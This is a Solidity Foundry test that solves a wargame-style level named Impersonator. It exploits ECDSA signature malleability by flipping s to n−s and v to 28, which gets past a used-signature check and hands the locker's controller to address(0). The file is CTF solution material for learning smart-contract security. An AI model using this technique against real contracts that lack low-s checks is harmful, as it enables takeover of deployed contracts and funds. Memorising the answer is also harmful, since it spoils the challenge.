// SPDX-License-Identifier: MIT
pragma solidity ^0.8.0;

import {Test} from "forge-std/Test.sol";
import {ImpersonatorFactory} from "../src/levels/ImpersonatorFactory.sol";
import {Impersonator, ECLocker} from "../src/levels/Impersonator.sol";

// Level 37: Impersonator —— EIP-2 签名 malleability
// ecrecover 裸调无 s 低半区检查：(r, s, v) 与 (r, n-s, 1-v) 恢复同一地址
// 翻转变体绕过 usedSignatures 的字节级去重 → changeController 把 controller 设成 address(0)
contract Level37_Impersonator_Test is Test {
    ImpersonatorFactory public factory;
    Impersonator public instance;
    ECLocker public locker;

    bytes32 public r = bytes32(uint256(11397568185806560130291530949248708355673262872727946990834312389557386886033));
    bytes32 public s = bytes32(uint256(54405834204020870944342294544757609285398723182661749830189277079337680158706));

    function setUp() public {
        factory = new ImpersonatorFactory();
        instance = Impersonator(factory.createInstance(address(0)));
        locker = instance.lockers(0);
        assertEq(locker.controller(), 0x42069d82D9592991704e6E41BF2589a76eAd1A91, "unexpected initial controller");
    }

    function test_Solve() public {
        // EIP-2 翻转：s' = n - s，v' = 27 → 28，恢复同一 controller
        uint256 n = 115792089237316195423570985008687907852837564279074904382605163141518161494337;
        bytes32 flippedS = bytes32(n - uint256(s));
        uint8 flippedV = 28;

        locker.changeController(flippedV, r, flippedS, address(0));

        assertEq(locker.controller(), address(0), "controller not zeroed");
        assertTrue(
            factory.validateInstance(payable(address(instance)), address(0)),
            "level 37 not cleared"
        );
    }
}
